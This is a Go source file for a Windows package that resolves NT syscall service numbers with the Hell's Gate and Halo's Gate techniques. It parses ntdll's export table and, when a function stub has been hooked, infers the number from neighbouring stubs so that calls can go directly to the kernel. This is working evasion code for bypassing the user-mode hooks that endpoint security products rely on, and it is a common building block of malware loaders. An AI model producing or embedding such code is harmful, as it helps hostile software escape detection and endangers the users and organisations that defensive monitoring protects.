//go:build windows

// Package winsys provides direct NT syscall dispatch via Hell's Gate / Halo's Gate
// SSN resolution, and a Plan9-asm syscall stub. No imports of syscall/windows
// packages that would call through ntdll — every NT call goes straight to the
// kernel via DoSyscall.
package winsys

import (
	"syscall"
	"unsafe"
)

var (
	modKernel32    = syscall.NewLazyDLL("kernel32.dll")
	procGetModHandle = modKernel32.NewProc("GetModuleHandleW")
)

// NtdllBase returns the base address of the in-process ntdll.dll.
func NtdllBase() uintptr {
	nameW, _ := syscall.UTF16PtrFromString("ntdll.dll")
	base, _, _ := procGetModHandle.Call(uintptr(unsafe.Pointer(nameW)))
	return base
}

// ResolveSSN walks the ntdll export table and returns the syscall service number
// for the named NT function.  If the function's stub is hooked (first bytes are
// not the expected mov r10,rcx / mov eax,imm32 sequence) it falls back to
// scanning neighbouring stubs (Halo's Gate) to infer the correct SSN.
func ResolveSSN(name string) uintptr {
	base := NtdllBase()
	if base == 0 {
		return 0
	}

	// IMAGE_DOS_HEADER → IMAGE_NT_HEADERS → IMAGE_EXPORT_DIRECTORY
	ntOff := *(*uint32)(unsafe.Pointer(base + 0x3C))
	expOff := *(*uint32)(unsafe.Pointer(base + uintptr(ntOff) + 0x88))
	if expOff == 0 {
		return 0
	}
	exp := base + uintptr(expOff)
	numNames := *(*uint32)(unsafe.Pointer(exp + 0x18))
	namesRVA := *(*uint32)(unsafe.Pointer(exp + 0x20))
	ordsRVA  := *(*uint32)(unsafe.Pointer(exp + 0x24))
	funcsRVA := *(*uint32)(unsafe.Pointer(exp + 0x1C))

	target := []byte(name)

	for i := uint32(0); i < numNames; i++ {
		nameRVA := *(*uint32)(unsafe.Pointer(base + uintptr(namesRVA) + uintptr(i)*4))
		pName := base + uintptr(nameRVA)
		// compare name
		match := true
		for j, c := range target {
			if *(*byte)(unsafe.Pointer(pName + uintptr(j))) != c {
				match = false
				break
			}
		}
		if !match {
			continue
		}
		// check null terminator
		if *(*byte)(unsafe.Pointer(pName + uintptr(len(target)))) != 0 {
			continue
		}

		ord := *(*uint16)(unsafe.Pointer(base + uintptr(ordsRVA) + uintptr(i)*2))
		funcRVA := *(*uint32)(unsafe.Pointer(base + uintptr(funcsRVA) + uintptr(ord)*4))
		stub := base + uintptr(funcRVA)

		// Hell's Gate: check for clean stub prologue
		// 4C 8B D1   mov r10, rcx
		// B8 xx xx   mov eax, <ssn>
		if *(*byte)(unsafe.Pointer(stub)) == 0x4C &&
			*(*byte)(unsafe.Pointer(stub+1)) == 0x8B &&
			*(*byte)(unsafe.Pointer(stub+2)) == 0xD1 &&
			*(*byte)(unsafe.Pointer(stub+3)) == 0xB8 {
			ssn := *(*uint16)(unsafe.Pointer(stub + 4))
			return uintptr(ssn)
		}

		// Halo's Gate: stub is hooked — scan neighbouring stubs for SSN
		// Each NT stub is typically 32 bytes apart; search ±32 stubs
		for delta := uintptr(1); delta <= 32; delta++ {
			// check stub above
			up := stub - delta*0x20
			if *(*byte)(unsafe.Pointer(up)) == 0x4C &&
				*(*byte)(unsafe.Pointer(up+1)) == 0x8B &&
				*(*byte)(unsafe.Pointer(up+2)) == 0xD1 &&
				*(*byte)(unsafe.Pointer(up+3)) == 0xB8 {
				ssn := *(*uint16)(unsafe.Pointer(up + 4))
				return uintptr(ssn) + delta
			}
			// check stub below
			down := stub + delta*0x20
			if *(*byte)(unsafe.Pointer(down)) == 0x4C &&
				*(*byte)(unsafe.Pointer(down+1)) == 0x8B &&
				*(*byte)(unsafe.Pointer(down+2)) == 0xD1 &&
				*(*byte)(unsafe.Pointer(down+3)) == 0xB8 {
				ssn := *(*uint16)(unsafe.Pointer(down + 4))
				return uintptr(ssn) - delta
			}
		}
		return 0
	}
	return 0
}
